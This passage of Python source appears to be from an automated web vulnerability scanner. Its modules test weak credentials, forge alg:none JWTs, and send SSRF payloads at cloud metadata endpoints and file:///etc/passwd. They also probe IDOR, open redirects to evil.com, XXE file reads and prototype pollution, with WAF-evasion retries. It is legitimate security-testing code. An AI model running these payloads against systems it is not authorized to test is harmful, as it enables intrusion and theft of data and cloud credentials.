                            bypass_resp = await _waf_bypass(scan_id, client, endpoint, full_url, "POST", json.dumps(creds), "Auth", state)
                            if bypass_resp:
                                resp = bypass_resp
                                t_dur = 0
                        try:
                            resp_data = resp.json()
                        except Exception:
                            resp_data = {}

                        test_results.append({
                            "endpoint": endpoint, "method": "POST",
                            "payload": json.dumps(creds),
                            "status": resp.status_code,
                            "body_snippet": resp.text[:500],
                            "has_token": bool(resp_data.get("token") or resp_data.get("access_token")),
                            "redirect": resp.headers.get("location", ""),
                        })

                        has_token = bool(resp_data.get("token") or resp_data.get("access_token"))
                        anomaly = "Auth token returned!" if has_token else ""
                        # Stream for anomalies or successful responses
                        if anomaly or resp.status_code == 200:
                            await _emit_http_request(scan_id, "POST", endpoint, resp.status_code, t_dur, "Auth", anomaly)

                        # Determine if authentication succeeded
                        success = False
                        if resp.status_code == 200 and resp_data:
                            if any(resp_data.get(k) for k in ["token", "access_token", "jwt",
                                                                "session", "authentication", "user"]):
                                success = True
                        if resp.status_code in (301, 302, 303) and resp.headers.get("location"):
                            loc = resp.headers.get("location", "").lower()
                            if any(w in loc for w in ["dashboard", "home", "profile", "admin"]):
                                success = True

                        if success:
                            await state.add_issue({
                                "vulnType": "Weak Credentials",
                                "severity": "high",
                                "endpoint": endpoint,
                                "method": "POST",
                                "payload": json.dumps(creds),
                                "proof": f"Login succeeded with {creds.get('email')}:{creds.get('password')} (HTTP {resp.status_code})",
                                "cwe": "CWE-521",
                                "request_meta": _build_request_meta("json", "email", creds),
                            }, email)
                            # Share discovered credentials with other modules
                            await state.post_finding("Auth", "credentials", {
                                "email": creds.get("email"), "password": creds.get("password"), "endpoint": endpoint
                            }, scan_id)
                            await _emit_worker_message(scan_id, "Auth Analyzer", "IDOR Analyzer",
                                f"Default creds found ({creds.get('email')}) — use these for privileged access testing.",
                                "finding")
                            # Request injection testing on authenticated routes
                            await state.assign_work("Auth", "Injection",
                                "Test SQL injection on authenticated endpoints using discovered credentials",
                                {"credentials": creds, "endpoint": endpoint}, scan_id)
                            break
                except Exception:
                    continue

            # Verify rate limiting is enforced
            await _emit_attempt(scan_id, endpoint, "POST", "Rate Limiting", "10 rapid requests")
            try:
                for _ in range(10):
                    await client.post(full_url, data={"email": "ratelimit@test.com", "password": "wrong"}, timeout=5)
                resp = await client.post(full_url, data={"email": "ratelimit@test.com", "password": "wrong"}, timeout=5)

                test_results.append({
                    "endpoint": endpoint, "method": "POST",
                    "payload": "11 rapid login attempts",
                    "status": resp.status_code,
                    "body_snippet": resp.text[:300],
                    "test_type": "rate_limiting",
                })

                if resp.status_code not in (429, 403):
                    await state.add_issue({
                        "vulnType": "Missing Rate Limiting",
                        "severity": "medium",
                        "endpoint": endpoint,
                        "method": "POST",
                        "payload": "11 rapid login attempts with incorrect password",
                        "proof": f"No throttling observed after 11 rapid requests (HTTP {resp.status_code})",
                        "cwe": "CWE-307",
                    }, email)
            except Exception:
                pass

        # Probe for JWT algorithm confusion (alg:none bypass)
        import base64 as _b64
        def _forge_jwt(payload_dict):
            h = _b64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b"=").decode()
            p = _b64.urlsafe_b64encode(json.dumps(payload_dict).encode()).rstrip(b"=").decode()
            return f"{h}.{p}."

        admin_paths = [ep.get("path", "") for ep in attack_surface.endpoints
                       if any(kw in ep.get("path", "").lower() for kw in ["admin", "panel", "dashboard", "management"])]
        # Supplement with well-known admin routes
        admin_paths += ["/administration", "/admin", "/api/admin", "/rest/admin"]

        for admin_path in set(admin_paths):
            fake_token = _forge_jwt({"sub": "admin@admin.com", "role": "admin", "iat": int(time.time())})
            full_url = f"{target_url.rstrip('/')}{admin_path}"
            await _emit_attempt(scan_id, admin_path, "GET", "JWT Bypass", "alg:none token")
            try:
                resp = await client.get(full_url, headers={"Authorization": f"Bearer {fake_token}"}, timeout=10)
                test_results.append({
                    "endpoint": admin_path, "method": "GET",
                    "payload": f"JWT alg:none (Bearer {fake_token[:50]}...)",
                    "status": resp.status_code,
                    "body_snippet": resp.text[:500],
                    "test_type": "jwt_bypass",
                })
                if resp.status_code == 200:
                    try:
                        data = resp.json()
                        if data and isinstance(data, (dict, list)):
                            await state.add_issue({
                                "vulnType": "JWT Algorithm Confusion",
                                "severity": "critical",
                                "endpoint": admin_path,
                                "method": "GET",
                                "payload": f"alg:none JWT token",
                                "proof": f"Admin route accessible using forged JWT with algorithm set to none. HTTP {resp.status_code}",
                                "cwe": "CWE-287",
                            }, email)
                    except Exception:
                        pass
            except Exception:
                continue

    # Run LLM-assisted evaluation
    await _llm_evaluate_results(scan_id, "Auth", test_results, state, email)


async def _test_request_forgery(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Probe endpoints for server-side request forgery using internal and cloud metadata URLs."""
    payloads = [
        # AWS metadata endpoint
        ("http://169.254.169.254/latest/meta-data/", ["ami-id", "instance-id", "meta-data"], {}),
        # GCP metadata endpoint
        ("http://metadata.google.internal/computeMetadata/v1/", ["project-id", "instance", "attributes"],
         {"Metadata-Flavor": "Google"}),
        # Azure metadata endpoint
        ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", ["compute", "vmId", "subscriptionId"],
         {"Metadata": "true"}),
        # Localhost probing
        ("http://127.0.0.1:22", ["ssh-", "openssh"], {}),
        ("file:///etc/passwd", ["root:x:0", "root:*:0"], {}),
        # IPv6 loopback variants
        ("http://[::1]:80/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        ("http://[::ffff:127.0.0.1]/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        # URL parser confusion techniques
        ("http://0x7f000001/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        ("http://0177.0.0.1/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        ("http://2130706433/", ["server at", "apache", "nginx", "iis", "directory listing"], {}),
        # Redirect-chained SSRF
        ("http://httpbin.org/redirect-to?url=http://169.254.169.254/latest/meta-data/",
         ["ami-id", "instance-id", "meta-data"], {}),
        # DNS rebinding
        ("http://7f000001.nip.io/", ["server at", "apache", "nginx"], {}),
        # Kubernetes service discovery
        ("http://kubernetes.default.svc/", ["kind", "apiVersion"], {}),
        # Docker host gateway
        ("http://172.17.0.1/", ["server at", "apache", "nginx"], {}),
        # IMDSv2 token endpoint
        ("http://169.254.169.254/latest/api/token", ["token", "ttl"], {"X-aws-ec2-metadata-token-ttl-seconds": "21600"}),
        # DNS-based localhost resolution
        ("http://localtest.me/", ["server at", "apache", "nginx"], {}),
    ]

    # Target only parameters and paths that plausibly accept URL input
    url_params = ["url", "link", "href", "src", "redirect", "next", "target", "callback", "return", "goto", "dest"]
    test_results = []

    async with httpx.AsyncClient(follow_redirects=False, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:

        for ep in attack_surface.endpoints:
            path = ep.get("path", "/")
            params = ep.get("params", [])
            method = ep.get("method", "GET").upper()
            full_url = f"{target_url.rstrip('/')}{path}"

            # Only test endpoints whose parameters or path suggest URL handling
            has_url_param = any(p.lower() in url_params for p in params) if params else False
            path_suggests_url = any(w in path.lower() for w in ["proxy", "fetch", "redirect", "url", "link", "callback"])

            if not has_url_param and not path_suggests_url:
                continue

            for payload, indicators, extra_headers in payloads:
                await _emit_attempt(scan_id, path, method, "SSRF", payload)
                try:
                    req_headers = {"User-Agent": "Mozilla/5.0 Phantom/1.0"}
                    req_headers.update(extra_headers)
                    if method == "POST":
                        resp = await client.post(full_url, json={"url": payload}, headers=req_headers, timeout=10)
                    else:
                        resp = await client.get(full_url, params={"url": payload}, headers=req_headers, timeout=10)

                    # Attempt WAF evasion on 403
                    if resp.status_code == 403:
                        bypass_resp = await _waf_bypass(scan_id, client, path, full_url, method, payload, "SSRF", state)
                        if bypass_resp:
                            resp = bypass_resp
                    body = resp.text.lower()

                    test_results.append({
                        "endpoint": path, "method": method, "payload": payload,
                        "status": resp.status_code, "body_snippet": body[:500],
                        "redirect": resp.headers.get("location", ""),
                        "extra_headers": extra_headers if extra_headers else None,
                    })

                    # Ignore error statuses — they do not indicate successful SSRF
                    if resp.status_code in (403, 404, 405, 500, 502, 503):
                        continue

                    # Stream interesting 2xx responses
                    if resp.status_code in (200, 201):
                        ssrf_anomaly = "SSRF response!" if any(ind in body for ind in indicators) else ""
                        await _emit_http_request(scan_id, method, path, resp.status_code, 0, "SSRF", ssrf_anomaly)

                    if any(ind in body for ind in indicators):
                        ssrf_type = "SSRF"
                        if "metadata" in payload.lower() or "169.254.169.254" in payload:
                            ssrf_type = "SSRF (Cloud Metadata)"
                        elif "redirect" in payload.lower():
                            ssrf_type = "SSRF (Redirect-based)"
                        elif any(x in payload for x in ["0x7f", "0177", "2130706433", "[::1]", "[::ffff"]):
                            ssrf_type = "SSRF (IP Bypass)"
                        await state.add_issue({
                            "vulnType": ssrf_type,
                            "severity": "critical",
                            "endpoint": path,
                            "method": method,
                            "payload": payload,
                            "proof": f"Internal resource content leaked in response (HTTP {resp.status_code})",
                            "cwe": "CWE-918",
                        }, email)
                        # Share discovered internal endpoint with other modules
                        await state.post_finding("SSRF", "internal_endpoint", {"url": payload, "via_endpoint": path}, scan_id)
                        break
                except Exception:
                    continue

    # Run LLM-assisted evaluation
    await _llm_evaluate_results(scan_id, "SSRF", test_results, state, email)


async def _test_direct_object_access(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Probe for insecure direct object references by manipulating sequential resource identifiers."""
    test_results = []

    # Consume credentials from auth module's intel board to test authenticated IDOR
    auth_headers = {}
    auth_token = None
    cred_intel = state.get_intel("credentials")
    if cred_intel:
        await broadcast_event(scan_id, "intel_consumed", {
            "consumer": "IDOR", "intel_type": "credentials", "count": len(cred_intel)
        }, time.time() * 1000)
        # Try to obtain a bearer token using discovered credentials
        for cred_entry in cred_intel:
            cred_data = cred_entry.get("data", {})
            login_endpoint = cred_data.get("endpoint", "")
            cred_email = cred_data.get("email", "")
            cred_password = cred_data.get("password", "")
            if login_endpoint and cred_email and cred_password:
                try:
                    login_url = login_endpoint if login_endpoint.startswith("http") else f"{target_url.rstrip('/')}{login_endpoint}"
                    async with httpx.AsyncClient(follow_redirects=True, timeout=10) as login_client:
                        login_resp = await login_client.post(login_url, json={"email": cred_email, "password": cred_password}, timeout=10)
                        if login_resp.status_code == 200:
                            try:
                                login_data = login_resp.json()
                                auth_token = login_data.get("token") or login_data.get("access_token") or login_data.get("authentication", {}).get("token")
                                if auth_token:
                                    auth_headers = {"Authorization": f"Bearer {auth_token}"}
                                    await broadcast_event(scan_id, "agent_thought", {
                                        "thought": f"IDOR: obtained auth token via {cred_email} for authenticated testing"
                                    }, time.time() * 1000)
                                    break
                            except Exception:
                                pass
                except Exception:
                    continue

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0", **auth_headers}) as client:

        for ep in attack_surface.endpoints:
            path = ep.get("path", "/")

            # Target paths containing numeric identifiers like /users/1, /api/items/123
            if not re.search(r'/\d+', path):
                continue

            # Substitute with neighboring IDs
            for test_id in [1, 2, 0, 999]:
                test_path = re.sub(r'/\d+', f'/{test_id}', path)
                full_url = f"{target_url.rstrip('/')}{test_path}"

                await _emit_attempt(scan_id, test_path, "GET", "IDOR", f"ID={test_id}")
                try:
                    resp = await client.get(full_url, timeout=10)
                    # Try WAF evasion on 403
                    if resp.status_code == 403:
                        bypass_resp = await _waf_bypass(scan_id, client, test_path, full_url, "GET", f"ID={test_id}", "IDOR", state)
                        if bypass_resp:
                            resp = bypass_resp

                    test_results.append({
                        "endpoint": test_path, "method": "GET",
                        "payload": f"ID={test_id}",
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                    })

                    if resp.status_code == 200:
                        try:
                            data = resp.json()
                            if data and isinstance(data, dict):
                                sensitive_fields = ["email", "username", "phone", "address",
                                                     "password", "token", "secret", "ssn", "credit"]
                                found = [k for k in data.keys() if any(s in k.lower() for s in sensitive_fields)]
                                if found:
                                    # Compare: does unauthenticated request also return same data?
                                    idor_proof = f"Sensitive fields ({', '.join(found)}) accessible with arbitrary ID (HTTP 200)"
                                    if auth_headers:
                                        try:
                                            async with httpx.AsyncClient(follow_redirects=True, timeout=10,
                                                                         headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as unauth_client:
                                                unauth_resp = await unauth_client.get(full_url, timeout=10)
                                                if unauth_resp.status_code == 200:
                                                    try:
                                                        unauth_data = unauth_resp.json()
                                                        if isinstance(unauth_data, dict):
                                                            unauth_found = [k for k in unauth_data.keys() if any(s in k.lower() for s in sensitive_fields)]
                                                            if unauth_found:
                                                                idor_proof += " — also accessible WITHOUT authentication (true IDOR)"
                                                    except Exception:
                                                        pass
                                        except Exception:
                                            pass
                                    await state.add_issue({
                                        "vulnType": "IDOR",
                                        "severity": "high",
                                        "endpoint": re.sub(r'/\d+', '/{id}', path),
                                        "method": "GET",
                                        "payload": f"Sequential ID access: {test_path}",
                                        "proof": idor_proof,
                                        "cwe": "CWE-639",
                                        "request_meta": _build_request_meta("params"),
                                    }, email)
                                    # Share leaked data fields with other modules
                                    await state.post_finding("IDOR", "leaked_data", {"fields": found, "endpoint": test_path}, scan_id)
                                    return
                        except Exception:
                            pass
                except Exception:
                    continue

        # Try appending IDs to API routes that lack them
        for route in attack_surface.api_routes:
            path = route.get("path", "")
            if not path or re.search(r'/\d+', path):
                continue

            for test_id in [1, 2]:
                test_path = f"{path.rstrip('/')}/{test_id}"
                full_url = f"{target_url.rstrip('/')}{test_path}"

                await _emit_attempt(scan_id, test_path, "GET", "IDOR", f"Appended ID={test_id}")
                try:
                    resp = await client.get(full_url, timeout=10)

                    test_results.append({
                        "endpoint": test_path, "method": "GET",
                        "payload": f"Appended ID={test_id}",
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                    })

                    if resp.status_code == 200:
                        try:
                            data = resp.json()
                            if data and isinstance(data, (dict, list)):
                                if isinstance(data, dict):
                                    sensitive_fields = ["email", "username", "phone", "password", "token"]
                                    found = [k for k in data.keys() if any(s in k.lower() for s in sensitive_fields)]
                                    if found:
                                        await state.add_issue({
                                            "vulnType": "IDOR",
                                            "severity": "high",
                                            "endpoint": f"{path}/{{id}}",
                                            "method": "GET",
                                            "payload": f"Accessing {test_path} without auth",
                                            "proof": f"Data containing sensitive fields ({', '.join(found)}) accessible without authorization (HTTP 200)",
                                            "cwe": "CWE-639",
                                        }, email)
                                        return
                        except Exception:
                            pass
                except Exception:
                    continue

        # Enumerate common REST collection endpoints for bulk data exposure
        rest_collections = set()
        for ep in attack_surface.endpoints:
            path = ep.get("path", "")
            match = re.match(r'^(/(api|rest|v\d+)/\w+)', path)
            if match:
                rest_collections.add(match.group(1))

        for collection in rest_collections:
            full_url = f"{target_url.rstrip('/')}{collection}"
            await _emit_attempt(scan_id, collection, "GET", "IDOR", "Collection listing")
            try:
                resp = await client.get(full_url, timeout=10)
                if resp.status_code == 200:
                    try:
                        data = resp.json()
                        # Determine if response contains a list of records
                        items = data if isinstance(data, list) else data.get("data", data.get("items", data.get("results", [])))
                        if isinstance(items, list) and len(items) > 1:
                            first = items[0] if items else {}
                            if isinstance(first, dict):
                                sensitive = ["email", "username", "phone", "password", "token",
                                           "secret", "ssn", "credit", "address", "card"]
                                found = [k for k in first.keys() if any(s in k.lower() for s in sensitive)]
                                test_results.append({
                                    "endpoint": collection, "method": "GET",
                                    "payload": "Collection listing without auth",
                                    "status": resp.status_code,
                                    "body_snippet": resp.text[:500],
                                    "record_count": len(items),
                                    "sensitive_fields": found,
                                })
                                if found:
                                    await state.add_issue({
                                        "vulnType": "IDOR — Unauthenticated Data Access",
                                        "severity": "high",
                                        "endpoint": collection,
                                        "method": "GET",
                                        "payload": f"GET {collection} — no auth required",
                                        "proof": f"Collection exposes {len(items)} records with sensitive fields: {', '.join(found)}",
                                        "cwe": "CWE-639",
                                    }, email)
                    except Exception:
                        pass
            except Exception:
                continue

    # Run LLM-assisted evaluation
    await _llm_evaluate_results(scan_id, "IDOR", test_results, state, email)


async def _test_architecture(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Leverage the deep model to reason about architectural authorization weaknesses from the attack surface structure."""
    await _emit_worker_message(scan_id, "Architecture Analyzer", "Recon",
        "Examining application architecture for authorization design flaws.", "request")

    # Build a summarized view of the surface (truncated to fit context window)
    surface_summary = {
        "endpoints": [{"path": ep.get("path"), "method": ep.get("method"), "statusCode": ep.get("statusCode"),
                       "authRequired": ep.get("authRequired"), "source": ep.get("source")}
                      for ep in attack_surface.endpoints[:50]],
        "forms": attack_surface.forms[:20],
        "auth_flows": attack_surface.auth_flows,
        "api_routes": [{"method": r.get("method"), "path": r.get("path")} for r in attack_surface.api_routes[:30]],
        "tech_stack": attack_surface.tech_stack,
        "subdomains": [s.get("subdomain") if isinstance(s, dict) else s for s in attack_surface.subdomains[:10]],
    }

    system = """You are a senior application security architect conducting black-box authorization review.
Given the mapped attack surface of a web application, identify structural authorization vulnerabilities.

Look for these 6 categories:
1. **IDOR patterns** — endpoints containing numeric IDs like /api/users/123, /orders/456
2. **Subscription tier bypass** — premium/billing/pro API routes that may not enforce entitlements
3. **Team/org boundary violations** — /api/team/{id}/ patterns where cross-tenant access might occur
4. **Workflow state bypass** — multi-step flows (checkout/verify/setup) where steps can potentially be skipped
5. **Role confusion** — admin endpoints that do not return 403 for unauthenticated requests
6. **API version discrepancies** — /api/v1/ vs /api/v2/ where legacy versions may lack access controls

For each finding, assign a confidence level:
- LOW (30-49%): pattern is suggestive but also common in well-secured apps
- MEDIUM (50-74%): strong structural signals, likely exploitable
- HIGH (75-95%): very strong signals, exploitation highly probable

Return ONLY a JSON array. Each item must have:
- vulnType: string (prefix with "Hypothesized: ", e.g. "Hypothesized: IDOR")
- severity: "low" | "medium" | "high" (bounded by confidence: low confidence caps at low severity, medium at medium, high uses natural severity)
- endpoint: string (the specific endpoint or pattern)
- method: "GET" | "POST"
- payload: string (what an attacker would attempt)
- proof: string (why this pattern is suspicious — cite specific endpoints/routes)
- confidence: number (30-95)
- cwe: string

Return [] if nothing suspicious is found. Be analytical, not speculative."""

    prompt = f"Analyze this attack surface for architectural authorization weaknesses:\n\n{json.dumps(surface_summary, indent=2, default=str)[:10000]}"

    try:
        raw = await asyncio.to_thread(invoke_deep_model, prompt, system)
        vulns = _extract_json_array(raw)
        if not vulns or not isinstance(vulns, list):
            return

        for v in vulns:
            if not isinstance(v, dict):
                continue
            if not v.get("vulnType") or not v.get("endpoint"):
                continue

            confidence = v.get("confidence", 50)
            # Enforce severity cap based on confidence level
            raw_severity = v.get("severity", "low")
            if confidence < 50:
                capped_severity = "low"
            elif confidence < 75:
                capped_severity = "medium" if raw_severity in ("medium", "high", "critical") else raw_severity
            else:
                capped_severity = raw_severity

            await state.add_issue({
                "vulnType": v.get("vulnType", "Hypothesized Vulnerability"),
                "severity": capped_severity,
                "endpoint": v.get("endpoint", ""),
                "method": v.get("method", "GET"),
                "payload": v.get("payload", ""),
                "proof": f"[Confidence: {confidence}%] {v.get('proof', 'Architectural analysis')}",
                "cwe": v.get("cwe", ""),
            }, email)

            await _emit_worker_message(scan_id, "Architecture Analyzer", "Report Agent",
                f"Hypothesized {capped_severity.upper()} issue ({confidence}% confidence): {v.get('vulnType')} at {v.get('endpoint')}",
                "alert" if capped_severity in ("high", "critical") else "finding")

    except Exception as e:
        print(f"[architecture-analyzer-error] {e}")
        traceback.print_exc()


async def _test_open_redirect(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Probe redirect and callback parameters for open redirect vulnerabilities."""
    redirect_params = ["redirect", "next", "url", "return", "returnTo", "goto", "dest",
                       "destination", "redir", "redirect_uri", "continue", "target", "callback"]
    test_results = []

    async with httpx.AsyncClient(follow_redirects=False, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        for ep in attack_surface.endpoints:
            path = ep.get("path", "/")
            params = ep.get("params", [])
            full_url = f"{target_url.rstrip('/')}{path}"

            # Only test endpoints whose params or path hint at redirect functionality
            target_params = [p for p in params if p.lower() in redirect_params]
            path_suggests = any(w in path.lower() for w in ["login", "auth", "redirect", "callback", "return", "logout"])

            if not target_params and not path_suggests:
                continue

            test_urls = [
                "https://evil.com",
                "//evil.com",
                "https://evil.com@legitimate.com",
                "/\\evil.com",
                "https://legitimate.com.evil.com",
                "javascript:alert(1)",
            ]

            param_names = target_params if target_params else redirect_params[:4]
            for param_name in param_names:
                for evil_url in test_urls:
                    await _emit_attempt(scan_id, path, "GET", "Open Redirect", evil_url)
                    try:
                        resp = await client.get(full_url, params={param_name: evil_url}, timeout=10)
                        location = resp.headers.get("location", "")

                        test_results.append({
                            "endpoint": path, "method": "GET",
                            "payload": f"{param_name}={evil_url}",
                            "status": resp.status_code,
                            "location": location,
                            "body_snippet": resp.text[:300],
                        })

                        if resp.status_code in (301, 302, 303, 307, 308):
                            if "evil.com" in location:
                                await state.add_issue({
                                    "vulnType": "Open Redirect",
                                    "severity": "medium",
                                    "endpoint": path,
                                    "method": "GET",
                                    "payload": f"{param_name}={evil_url}",
                                    "proof": f"Server redirects to attacker-controlled domain: Location: {location} (HTTP {resp.status_code})",
                                    "cwe": "CWE-601",
                                }, email)
                                break
                    except Exception:
                        continue

    await _llm_evaluate_results(scan_id, "Open Redirect", test_results, state, email)


async def _test_xml_injection(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Probe for XML External Entity injection on endpoints that process XML input."""
    xxe_payloads = [
        # Standard XXE file read
        ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
         ["root:x:0", "root:*:0", "daemon:"]),
        # Parameter entity based XXE
        ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname">%xxe;]><foo>test</foo>',
         []),
        # Blind XXE via error message
        ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///nonexistent">]><foo>&xxe;</foo>',
         ["no such file", "failed to open", "i/o error", "filenotfound"]),
        # XXE embedded in SVG
        ('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>',
         []),
    ]

    test_results = []
    xml_content_types = ["application/xml", "text/xml", "application/soap+xml", "application/xhtml+xml"]

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        # Identify endpoints likely to accept XML
        xml_endpoints = []
        for ep in attack_surface.endpoints:
            ct = ep.get("contentType", "")
            path = ep.get("path", "")
            if any(x in ct.lower() for x in ["xml", "soap"]):
                xml_endpoints.append(ep)
            elif any(w in path.lower() for w in ["xml", "soap", "feed", "rss", "upload", "import", "parse"]):
                xml_endpoints.append(ep)

        # Include forms with file upload fields
        for form in attack_surface.forms:
            fields = form.get("fields", [])
            has_file = any(
                (f.get("type", "") == "file" if isinstance(f, dict) else False)
                for f in fields
            )
            if has_file:
                xml_endpoints.append({"path": form.get("action", ""), "method": "POST"})

        # Also try all API endpoints with XML content type
        for ep in attack_surface.endpoints[:30]:
            path = ep.get("path", "")
            if re.match(r'^/(api|rest|v\d+)/', path):
                xml_endpoints.append(ep)

        tested = set()
        for ep in xml_endpoints:
            path = ep.get("path", "/")
            if path in tested:
                continue
            tested.add(path)
            full_url = path if path.startswith("http") else f"{target_url.rstrip('/')}{path}"

            for xml_payload, indicators in xxe_payloads:
                await _emit_attempt(scan_id, path, "POST", "XXE", xml_payload[:60])
                try:
                    resp = await client.post(
                        full_url,
                        content=xml_payload.encode(),
                        headers={"Content-Type": "application/xml", "User-Agent": "Mozilla/5.0 Phantom/1.0"},
                        timeout=10
                    )
                    body = resp.text.lower()

                    test_results.append({
                        "endpoint": path, "method": "POST",
                        "payload": xml_payload[:200],
                        "status": resp.status_code,
                        "body_snippet": body[:500],
                        "content_type": resp.headers.get("content-type", ""),
                    })

                    if indicators and any(ind in body for ind in indicators):
                        await state.add_issue({
                            "vulnType": "XML External Entity (XXE)",
                            "severity": "critical",
                            "endpoint": path,
                            "method": "POST",
                            "payload": xml_payload[:300],
                            "proof": f"XXE payload caused file content disclosure (HTTP {resp.status_code})",
                            "cwe": "CWE-611",
                        }, email)
                        break

                    # Detect XML parser engagement through error messages
                    xml_error_indicators = ["xml parsing", "sax", "xml error", "entity", "dtd", "doctype"]
                    if any(ind in body for ind in xml_error_indicators):
                        test_results[-1]["xml_processed"] = True

                except Exception:
                    continue

    await _llm_evaluate_results(scan_id, "XXE", test_results, state, email)


async def _test_prototype_pollution(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Probe for prototype pollution in JavaScript/Node.js backends via __proto__ and constructor manipulation."""
    # Only proceed if tech stack indicates a JS backend
    tech = attack_surface.tech_stack
    is_js_backend = any(t.lower() in str(tech).lower() for t in ["node", "express", "next", "nuxt", "koa", "fastify", "nest"])

    if not is_js_backend and not any("application/json" in ep.get("contentType", "") for ep in attack_surface.endpoints[:20]):
        return  # Not relevant for non-JS backends

    pollution_payloads = [
        {"__proto__": {"polluted": "true"}},
        {"constructor": {"prototype": {"polluted": "true"}}},
        {"__proto__": {"isAdmin": True}},
        {"__proto__": {"status": 200}},
        {"__proto__": {"role": "admin"}},
    ]

    test_results = []

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        api_endpoints = [ep for ep in attack_surface.endpoints
                        if re.match(r'^/(api|rest|v\d+)/', ep.get("path", ""))]

        for ep in api_endpoints[:20]:
            path = ep.get("path", "/")
            full_url = f"{target_url.rstrip('/')}{path}"

            for payload in pollution_payloads:
                await _emit_attempt(scan_id, path, "POST", "Prototype Pollution", json.dumps(payload)[:60])
                try:
                    # Submit the pollution payload
                    resp = await client.post(full_url, json=payload, timeout=10)

                    test_results.append({
                        "endpoint": path, "method": "POST",
                        "payload": json.dumps(payload),
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                    })

                    # Check if pollution manifested in the response
                    if resp.status_code == 200:
                        try:
                            data = resp.json()
                            if isinstance(data, dict) and data.get("polluted") == "true":
                                await state.add_issue({
                                    "vulnType": "Prototype Pollution",
                                    "severity": "high",
                                    "endpoint": path,
                                    "method": "POST",
                                    "payload": json.dumps(payload),
                                    "proof": f"__proto__ pollution visible in response — injected property appeared (HTTP {resp.status_code})",
                                    "cwe": "CWE-1321",
                                }, email)
                                break
                        except Exception:
                            pass

                    # Verify persistence by checking if a follow-up GET reflects the pollution
                    try:
                        check_resp = await client.get(full_url, timeout=8)
                        if check_resp.status_code == 200:
                            try:
                                check_data = check_resp.json()
                                if isinstance(check_data, dict) and check_data.get("polluted") == "true":
                                    await state.add_issue({
                                        "vulnType": "Prototype Pollution",
                                        "severity": "high",
                                        "endpoint": path,
                                        "method": "POST",
                                        "payload": json.dumps(payload),
                                        "proof": f"Server-side prototype pollution: injected property persists across separate requests",
                                        "cwe": "CWE-1321",
                                    }, email)
                                    break
                            except Exception:
                                pass
                    except Exception:
                        pass

                except Exception:
                    continue

        # Specifically target merge/update/settings endpoints
        merge_paths = [ep.get("path", "") for ep in attack_surface.endpoints
                      if any(w in ep.get("path", "").lower() for w in ["merge", "update", "patch", "settings", "config", "preferences"])]
        for path in merge_paths[:10]:
            full_url = f"{target_url.rstrip('/')}{path}"
            deep_payload = {"a": {"__proto__": {"polluted": "true"}}}
            try:
                resp = await client.put(full_url, json=deep_payload, timeout=10)
                test_results.append({
                    "endpoint": path, "method": "PUT",
                    "payload": json.dumps(deep_payload),
                    "status": resp.status_code,
                    "body_snippet": resp.text[:500],
                })
            except Exception:
                continue

    await _llm_evaluate_results(scan_id, "Prototype Pollution", test_results, state, email)


async def _test_security_headers_deep(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Perform thorough security header analysis — checks root headers and detects per-endpoint inconsistencies."""
    required_headers = {
        "strict-transport-security": ("Missing HSTS", "medium", "CWE-319"),
        "x-content-type-options": ("Missing X-Content-Type-Options", "low", "CWE-16"),
        "x-frame-options": ("Missing X-Frame-Options (Clickjacking)", "medium", "CWE-1021"),
        "content-security-policy": ("Missing Content-Security-Policy", "medium", "CWE-16"),
    }

    severity_bump = {"low": "medium", "medium": "high", "high": "critical", "critical": "critical"}

    await _emit_worker_message(scan_id, "Header Analyzer", "Recon",
        "Inspecting security headers across all mapped endpoints.", "request")

    await _emit_attempt(scan_id, "/", "GET", "Security Headers", "Deep header analysis")

    # 1. Check root-level headers
    for header, (vuln_type, severity, cwe) in required_headers.items():
        # HSTS is irrelevant for plain HTTP targets
        if header == "strict-transport-security" and target_url.startswith("http://"):
            continue
        if header not in attack_surface.headers:
            await state.add_issue({
                "vulnType": vuln_type,
                "severity": severity,
                "endpoint": "/",
                "method": "GET",
                "payload": f"Header '{header}' not present",
                "proof": f"Response is missing the security header: {header}",
                "cwe": cwe,
            }, email)

    # 2. Detect inconsistencies across endpoints
    ep_headers = attack_surface.endpoint_headers
    if len(ep_headers) < 2:
        await _emit_worker_message(scan_id, "Header Analyzer", "Report Agent",
            f"Header review complete. Inspected {len(ep_headers)} endpoint(s).", "finding")
        return

    # Prioritize auth-related endpoints, then sample up to 10 others
    auth_paths = [p for p in ep_headers if any(w in p.lower() for w in
                  ["login", "signin", "signup", "register", "auth", "oauth", "admin"])]
    other_paths = [p for p in ep_headers if p not in auth_paths][:10]
    check_paths = list(set(auth_paths + other_paths))

    if not check_paths:
